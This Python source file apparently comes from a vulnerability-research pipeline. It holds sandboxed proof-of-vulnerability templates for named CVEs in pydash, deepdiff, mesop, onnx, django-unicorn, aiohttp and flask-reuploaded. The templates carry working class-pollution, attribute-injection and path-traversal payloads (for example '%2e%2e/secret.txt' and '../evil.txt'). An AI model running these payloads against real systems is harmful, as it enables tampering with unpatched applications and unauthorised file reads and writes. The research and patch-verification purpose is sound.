"""Witness templates shipped INTO the Docker sandbox (one per vuln_type).

Each template is a self-contained Python program that:
  - runs a Hypothesis search biased by the Delta-extracted alphabet (IMPLEMENT),
  - applies the candidate input via the package's public entry API,
  - checks a CWE oracle / canary,
  - prints machine-readable verdict lines: POV_WITNESS / ORACLE / POV_RESULT.
The host pipeline fills {ALPHABET}, {ENTRY}, {SENTINEL} via str.format-safe %.
"""

CLASS_POLLUTION = r'''
import sys
import pydash
from hypothesis import find, settings, strategies as st
from hypothesis.errors import NoSuchExample

ALPHABET = %(alphabet)s          # K_Delta from patch guard (dunder gateways)
ATTRS    = ["shared", "value", "x", "config", "polluted"]
SENTINEL = "%(sentinel)s"

def make_victim():
    # fresh, isolated class per trial: pollution must not leak across examples
    return type("Victim", (), {"shared": "clean"})

def triggers(path):
    V = make_victim(); inst = V()
    try:
        pydash.set_(inst, path, SENTINEL)        # ENTRY API: pydash.set_(obj, dotted_path, value)
    except Exception:
        return False
    return V.shared == SENTINEL                  # ORACLE: class-level (cross-instance) pollution

seg1 = st.sampled_from(ALPHABET)
seg2 = st.sampled_from(ATTRS)
strat = st.builds(lambda a, b: f"{a}.{b}", seg1, seg2)
try:
    w = find(strat, triggers, settings=settings(max_examples=300, database=None, derandomize=True))
    print("POV_WITNESS:", repr(w))
    print("ORACLE: TRIGGERED (class attr polluted cross-instance)")
    print("POV_RESULT: SUCCESS")
except NoSuchExample:
    print("POV_WITNESS: none")
    print("ORACLE: not triggered")
    print("POV_RESULT: FAIL")
'''

# deepdiff (CVE-2025-58367): class pollution via a crafted Delta whose flat-row path
# traverses dunder attributes (__globals__) to mutate a module-global. The two dunder
# gateways of the GETATTR chain are drawn FROM the Delta-extracted ALPHABET, so the
# delta-blind ablation (generic alphabet, no dunder) substitutes non-dunder names into
# those positions and the chain no longer reaches module globals -> FAIL. This makes
# --blind a genuine ablation of the guard-delta, not a no-op.
DEEPDIFF_CLASS_POLLUTION = r'''
import pickle
from deepdiff import Delta
from deepdiff import serialization
Opcode = None
for mod in ("deepdiff.helper", "deepdiff.delta", "deepdiff"):
    try:
        Opcode = getattr(__import__(mod, fromlist=["Opcode"]), "Opcode", None)
        if Opcode: break
    except Exception:
        pass
ALPHABET = %(alphabet)s            # K_Delta from patch guard (dunder gateways), or blind generic
SENTINEL = "%(sentinel)s"
def pick(cands):                   # a gateway FROM the alphabet; blind -> generic (breaks chain)
    for c in cands:
        if c in ALPHABET: return c
    return ALPHABET[0]
FUNC = pick(["__repr__", "__init__", "__reduce__"])   # function attr carrying __globals__
GLOB = pick(["__globals__"])
before = set(serialization.SAFE_TO_IMPORT)
pollute = pickle.dumps({
    "values_changed": {"root['tmp']": {"new_value": Opcode("", 0, 0, 0, 0)}},
    "set_item_added": {(("root", "GETATTR"), ("tmp", "GET"), (FUNC, "GETATTR"),
        (GLOB, "GETATTR"), ("sys", "GET"), ("modules", "GETATTR"),
        ("deepdiff.serialization", "GET"), ("SAFE_TO_IMPORT", "GETATTR")): set([SENTINEL])}})
try:
    {"tmp": "foobar"} + Delta(pollute)          # ENTRY: dict + Delta(crafted)
    polluted = SENTINEL in serialization.SAFE_TO_IMPORT and SENTINEL not in before
    print("POV_WITNESS: gateway", repr((FUNC, GLOB)), "-> SAFE_TO_IMPORT module-global")
    print("ORACLE: module-global polluted =", polluted)
    print("POV_RESULT:", "SUCCESS" if polluted else "FAIL")
except Exception as e:
    print("ORACLE: blocked", type(e).__name__, str(e)[:60])
    print("POV_RESULT: FAIL")
'''

# mesop (CVE-2025-30358): class pollution via update_dataclass_from_json. The recursive
# updater does setattr along attribute names taken straight from attacker JSON keys; a
# dunder gateway (__class__) reaches the shared class object, and the inner key mutates a
# class-level attribute (__qualname__) visible cross-instance. The outer gateway is drawn
# FROM the Delta-extracted ALPHABET, so the delta-blind ablation (generic alphabet) puts a
# non-dunder key there, hasattr() fails, and no pollution occurs -> FAIL. The patch guard
# rejects the dunder gateway outright (startswith/endswith '__' -> raise).
MESOP_CLASS_POLLUTION = r'''
import json as _json
from dataclasses import dataclass
from mesop.dataclass_utils.dataclass_utils import update_dataclass_from_json

ALPHABET = %(alphabet)s            # K_Delta from patch guard (dunder gateways), or blind generic
SENTINEL = "%(sentinel)s"
def pick(cands):                   # a gateway FROM the alphabet; blind -> generic (breaks chain)
    for c in cands:
        if c in ALPHABET: return c
    return ALPHABET[0]
GATE = pick(["__class__", "__dict__"])          # dunder gateway to the shared class object

@dataclass
class State:
    val: str = "clean"

before = State.__qualname__
payload = _json.dumps({GATE: {"__qualname__": SENTINEL}})   # {gateway: {class-attr: sentinel}}
try:
    update_dataclass_from_json(State(), payload)   # ENTRY: update_dataclass_from_json(state, json)
    polluted = (State.__qualname__ == SENTINEL) and (before != SENTINEL)
    print("POV_WITNESS: gateway", repr(GATE), "-> class __qualname__ polluted cross-instance")
    print("ORACLE: class attr polluted =", polluted)
    print("POV_RESULT:", "SUCCESS" if polluted else "FAIL")
except Exception as e:
    print("ORACLE: blocked", type(e).__name__, str(e)[:60])
    print("POV_RESULT: FAIL")
'''

# onnx (CVE-2026-34445): ExternalDataInfo.__init__ does `setattr(self, key, val)` for every
# external_data entry of a TensorProto -> arbitrary attribute injection (CWE-915). The fix
# adds a 5-key whitelist ({location,offset,length,checksum,basepath}); ANY key outside it
# triggers, so a delta-blind generic name injects just as well as any patch token -> the
# guard is a key-whitelist and Delta is redundant (bounded: trigger = complement of a fixed
# 5-key set). Not a dunder-gateway pollution; the differential is whitelist-vs-open setattr.
ONNX_ATTR_INJECTION = r'''
import onnx
from onnx.external_data_helper import ExternalDataInfo
ALPHABET = %(alphabet)s
SENTINEL = "%(sentinel)s"
WHITELIST = {"location", "offset", "length", "checksum", "basepath"}
# onnx's trigger is any key OUTSIDE the whitelist; setattr on a dunder key with a string
# value raises, so the effective alphabet is the non-dunder generic names (a delta-blind
# generator already carries these). Fall back to a generic candidate so the witness drives
# under both arms -- both succeed, which is exactly the Delta-redundant reading.
CANDIDATES = [k for k in ALPHABET if not (k.startswith("__") and k.endswith("__"))] \
             + ["injected_attr", "evil_attr"]
hit = None
for key in CANDIDATES:
    if key in WHITELIST:            # a whitelisted key is not an injection
        continue
    t = onnx.TensorProto()
    e = t.external_data.add(); e.key = key; e.value = SENTINEL
    try:
        info = ExternalDataInfo(t)   # ENTRY: ExternalDataInfo(TensorProto with external_data)
    except Exception:
        continue
    if getattr(info, key, None) == SENTINEL:   # ORACLE: non-whitelisted attribute injected
        hit = key; break
print("POV_WITNESS:", repr(hit))
print("ORACLE: non-whitelisted attribute injected =", hit is not None)
print("POV_RESULT:", "SUCCESS" if hit else "FAIL")
'''

# django-unicorn (CVE-2025-24370): the payload property-name walker splits a dotted name
# and traverses attributes; a dunder gateway (__class__) reaches a shared class object and
# the last segment setattrs a class-level attribute cross-instance. The gateway is drawn
# FROM the Delta-extracted ALPHABET, so a no-dunder strawman blind fails, but the FAIR
# canonical dunder alphabet (which every Python attacker carries) succeeds == Delta redundant.
# The patch rejects any dunder part (startswith/endswith '__' -> AssertionError). A plain
# object field is used so the walk's last step falls to setattr (not the component's
# _set_property dispatch).
DJANGO_UNICORN_CLASS_POLLUTION = r'''
import django
from django.conf import settings
settings.configure(DEBUG=True, DATABASES={}, INSTALLED_APPS=["django_unicorn"],
    UNICORN={"APPS": []}, SECRET_KEY="x", TEMPLATES=[], MIDDLEWARE=[])
django.setup()
from django_unicorn.components import UnicornView
from importlib import import_module

ALPHABET = %(alphabet)s
SENTINEL = "%(sentinel)s"
GATE = next((c for c in ALPHABET if c in ("__class__", "__dict__")), ALPHABET[0])

class Plain:                      # plain field: no _set_property -> walk falls to setattr
    polluted = "clean"

class Victim(UnicornView):
    template_name = "x.html"
    obj = Plain()

def make_component():
    for kw in ({"component_name": "v", "component_id": "v"}, {"component_name": "v"},
               {"component_id": "v"}, {}):
        try:
            return Victim(**kw)
        except Exception:
            continue
    return None

def call_setter(comp, name, value):
    try:
        v = import_module("django_unicorn.views")
        if hasattr(v, "_set_property_from_payload"):
            v._set_property_from_payload(comp, {"name": name, "value": value}, {}); return
    except Exception:
        raise
    u = import_module("django_unicorn.views.action_parsers.utils")
    u.set_property_value(comp, name, value, {}, comp)

comp = make_component()
before = Plain.polluted
name = "obj." + GATE + ".polluted"
blocked = ""
try:
    call_setter(comp, name, SENTINEL)   # ENTRY: payload property-name walker
except Exception as e:
    blocked = type(e).__name__ + ":" + str(e)[:50]
polluted = (Plain.polluted == SENTINEL and before != SENTINEL)
print("POV_WITNESS:", repr(name), "gateway", repr(GATE))
if blocked:
    print("ORACLE: blocked", blocked)
print("ORACLE: class attr polluted cross-instance =", polluted)
print("POV_RESULT:", "SUCCESS" if polluted else "FAIL")
'''

# aiohttp (CVE-2024-23334): static file serving with follow_symlinks=True resolved a
# request path without a lexical normpath/relative_to guard, so a URL-encoded traversal
# (%2e%2e/) read a file outside the served root. The fix adds normpath + relative_to before
# resolve. Driven in-process with aiohttp's TestClient (first web-server path-traversal case);
# raw ../ is collapsed by URL normalization, so the trigger is the URL-encoded form (a
# transport-layer traversal token beyond the minimal ../ canonical set).
AIOHTTP_PATH_TRAVERSAL = r'''
import asyncio, os, tempfile
from aiohttp import web
from aiohttp.test_utils import TestServer, TestClient
from yarl import URL
SENTINEL = "%(sentinel)s"
async def run():
    base = tempfile.mkdtemp()
    root = os.path.join(base, "root", "sub"); os.makedirs(root)
    open(os.path.join(base, "root", "secret.txt"), "w").write(SENTINEL)
    app = web.Application()
    app.router.add_static("/s", root, follow_symlinks=True)
    client = TestClient(TestServer(app)); await client.start_server()
    hit = False
    for p in ("/s/%%2e%%2e/secret.txt", "/s/..%%2fsecret.txt", "/s/%%2e%%2e%%2fsecret.txt"):
        try:
            r = await client.get(URL(p, encoded=True)); t = await r.text()
            if SENTINEL in t: hit = p; break
        except Exception: pass
    await client.close(); return hit
got = asyncio.new_event_loop().run_until_complete(run())
print("POV_WITNESS:", repr(got))
print("ORACLE: file outside served root read =", bool(got))
print("POV_RESULT:", "SUCCESS" if got else "FAIL")
'''

# flask-reuploaded (CVE-2026-27641): UploadSet.save(storage, name=...) joined the name into
# the upload dest without sanitizing, so a name with `../` writes the uploaded file OUTSIDE
# the served root (path-traversal WRITE). The fix applies secure_filename() to folder+name
# and a startswith(dest) check. Driven in-process (Flask app + a FileStorage). A file-write
# traversal (contrast with aiohttp's file-read), on a different web framework.
FLASK_REUPLOADED_PATH_TRAVERSAL = r'''
import os, tempfile
from io import BytesIO
from flask import Flask
from flask_uploads import UploadSet, configure_uploads, ALL
from werkzeug.datastructures import FileStorage
SENTINEL = "%(sentinel)s"
base = tempfile.mkdtemp(); dest = os.path.join(base, "uploads"); os.makedirs(dest)
app = Flask(__name__); files = UploadSet("files", ALL)
app.config["UPLOADED_FILES_DEST"] = dest; configure_uploads(app, files)
hit = None
with app.app_context():
    for name in ("../evil.txt", "../../evil.txt", "..%%2fevil.txt"):
        try: files.save(FileStorage(stream=BytesIO(SENTINEL.encode()), filename="x.txt"), name=name)
        except Exception: pass
    probe = os.path.join(base, "evil.txt")
    if os.path.isfile(probe) and open(probe).read() == SENTINEL: hit = probe
print("POV_WITNESS:", repr(hit))
print("ORACLE: file written outside upload dest =", bool(hit))
print("POV_RESULT:", "SUCCESS" if hit else "FAIL")
'''

# keyed by package first (custom witness), else by vuln_type
TEMPLATES = {"class_pollution": CLASS_POLLUTION, "deepdiff": DEEPDIFF_CLASS_POLLUTION,
             "mesop": MESOP_CLASS_POLLUTION, "onnx": ONNX_ATTR_INJECTION,
             "django-unicorn": DJANGO_UNICORN_CLASS_POLLUTION,
             "aiohttp": AIOHTTP_PATH_TRAVERSAL,
             "flask-reuploaded": FLASK_REUPLOADED_PATH_TRAVERSAL}
